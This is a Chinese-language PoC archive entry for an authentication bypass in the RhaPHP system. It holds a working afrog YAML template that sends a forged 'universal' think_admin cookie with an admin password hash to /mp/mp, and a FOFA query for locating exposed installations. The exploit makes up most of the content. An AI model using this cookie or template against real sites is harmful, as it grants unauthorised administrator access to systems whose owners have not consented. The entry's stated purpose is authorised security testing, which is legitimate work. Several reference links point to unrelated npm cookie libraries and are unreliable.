---
title: 'rhaphp-universal-cookie: RHaphp universal cookie'
cve: ''
severity: 高危
type: ''
vendor: ''
product: RHaphp universal cookie
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/rhaphp-universal-cookie.yaml
biupoc_url: https://poc.biu.life/ti/lzOTX0IM4TBE1paZkdilJr9SlK4egOTY9axFmjB2Nw6de4sBi4bzZIXBf3OyO2dsyhhp_BkGEFypLg
references:
- https://github.com/geesondog/rhaphp
- https://www.npmjs.com/package/universal-cookie
- https://github.com/microcipcip/cookie-universal
- https://www.npmjs.com/package/universal-cookie-express
- https://npmjs.com/package/cookie-universal
---

# rhaphp-universal-cookie: RHaphp universal cookie

> 数据来源：[BiuPoC](https://poc.biu.life/ti/lzOTX0IM4TBE1paZkdilJr9SlK4egOTY9axFmjB2Nw6de4sBi4bzZIXBf3OyO2dsyhhp_BkGEFypLg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：RHaphp universal cookie
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: app="RhaPHP系统安装"

## PoC

```yaml
id: rhaphp-universal-cookie

info:
  name: RHaphp universal cookie
  author: lsqm
  severity: high
  verified: true
  description: |-
    fofa: app="RhaPHP系统安装"
  created: 2023/06/25
  tags: rhaphp,cookie

rules:
  r0:
    request:
      method: GET
      path: /mp/mp
      headers:
        Cookie: think_admin=think%3A%7B%22id%22%3A%221%22%2C%22admin_name%22%3A%22admin%22%2C%22password%22%3A%22c77c2771505679b013eac4a6dbb3c6c7%22%2C%22status%22%3A%221%22%2C%22ip%22%3A%22127.0.0.1%22%2C%22last_time%22%3A%221664263362%22%2C%22rand_str%22%3A%22spDjRC%22%2C%22admin_id%22%3A%221%22%7D;PHPSESSID=598c2a7c00f8b59fe4d35d802166e2ed
    expression: response.status == 200 && response.body.bcontains(b"自动回复") && response.body.ibcontains(b"RhaPHP")
expression: r0()
```

独立文件：[`pocs/2025/2025_rhaphp-universal-cookie-rhaphp-universal-cookie.yaml`](../../pocs/2025/2025_rhaphp-universal-cookie-rhaphp-universal-cookie.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/rhaphp-universal-cookie.yaml
- https://github.com/geesondog/rhaphp
- https://www.npmjs.com/package/universal-cookie
- https://github.com/microcipcip/cookie-universal
- https://www.npmjs.com/package/universal-cookie-express
- https://npmjs.com/package/cookie-universal
